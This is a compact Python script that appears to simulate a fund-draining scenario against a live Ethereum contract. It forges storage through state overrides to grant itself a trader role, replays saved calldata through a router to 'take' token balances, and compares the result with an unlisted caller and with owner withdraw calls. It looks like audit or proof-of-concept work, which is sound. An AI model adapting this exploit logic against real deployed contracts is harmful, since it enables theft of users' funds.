from w21 import *
V='0xb5378cf59f35e6e8bf5679ec6c22d1c5ff912433';L='0x111111125421ca6dc452d289314280a0f8842a65';J='0x'+'3'*40;live='0xbc41acbaf1c69803eaf8e5f6b14be0f466e6b0fe'
d=bytes.fromhex(open('/tmp/w9/tv.hex').read().strip()[2:]);me=addr(0xA11CE)
base=[0x9016d09d72d40fdae2fd8ceac6b6234c7706214fd39c1cd1e609a0528c199300]
sl=[int('441cf28193cc5790f23dc441896abfdea6b8f2b49b1dce715a91d4ce5dcbb701',16)]
if not sl:
    c=rpc('eth_getCode',['0x013d0dc75808d097b00a1ce8dc6d464fb7c7746e',hex(B)])
    for h in set(re.findall(r'7f([0-9a-f]{64})',c)):
        for o in range(6):
            v=(int(h,16)+o)%2**256;k='0x'+keccak(pad(live)+W(v)).hex()
            if int(rpc('eth_getStorageAt',[V,k,hex(B)]),16):sl=[v];print('namespaced',hex(v))
o={V:{'stateDiff':{mp(me,sl[0]):one}},J:{'code':'0x600160005260206000f3'},X:{'code':seq([(L,d)],(U,cd('balanceOf(address)',['address'],[X])))}}
r=ec(X,'0x00000000',o);print('take',r,int(r,16) if r[:3]!='ERR' else '',bal(U,V));o2={k:v for k,v in o.items() if k!=V};print('not listed',ec(X,'0x00000000',o2))
off='0x'+cd('setTrader(address,bool)',['address','bool'],[live,False]).hex();ow='0x'+get(V,'owner()')[26:]
print('off',ec(V,off,None,ow),ec(V,off,None,live));wd='0x'+cd('withdraw(address,address,uint256)',['address','address','uint256'],[U,ow,bal(U,V)]).hex();print('withdraw',ec(V,wd,None,ow),ec(V,wd,None,live))
yaml.safe_dump(dict(take=o,real=o2,r=r,off=off,wd=wd,ow=ow,live=live,amt=bal(U,V)),open('/tmp/w9/tv.yaml','w'))
